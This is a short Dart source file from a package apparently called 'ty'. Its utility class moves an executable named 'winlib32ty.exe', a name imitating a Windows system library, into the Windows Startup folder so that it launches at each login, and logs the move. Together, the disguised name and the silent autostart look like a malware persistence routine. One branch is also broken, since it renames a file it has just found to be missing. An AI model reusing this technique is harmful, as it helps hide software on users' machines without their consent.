import 'dart:io';

import 'package:ty/src/enviroment/enviroments.dart';
import 'package:ty/src/logger/log_manager.dart';

class Utils {
  static String get _createTemp => Enviroments.createTemp;
  static String? get _tempWindows => Enviroments.getTempWindows;

  static String? get _startup => Enviroments.getStartupPath;

  static final String _fileName = 'winlib32ty.exe';
  static File? _fileMove;

  static Future<void> createFolderTemp() async {
    final Directory temp = Directory(_createTemp);

    if (!await temp.exists()) {
      await temp.create(recursive: false);
    }
  }

  static Future<void> autoMoveExecutable() async {
    if (_tempWindows != null) {
      final Directory tempWindows = Directory(_tempWindows!);

      try {
        if (await tempWindows.exists()) {
          final String currentPath = Directory.current.path;

          final File currentWatchdogFile = File('$currentPath\\$_fileName');
          final File startupWatchdogFile = File('$_startup\\$_fileName');

          if (!await currentWatchdogFile.exists()) {
            final File winlib32wdTemp = File('$_tempWindows\\$_fileName');

            if (await winlib32wdTemp.exists()) {
              _fileMove = await currentWatchdogFile.rename(
                startupWatchdogFile.path,
              );

              await LogManager.onLog(
                '<ty> ${_fileMove?.path} movido!',
                statusError: 'MOVE',
              );
            }
          } else {
            _fileMove = await currentWatchdogFile.rename(
              startupWatchdogFile.path,
            );
          }
        }
      } catch (err) {
        await LogManager.onLog('<ty> ${err.toString()}');
      }
    }
  }
}
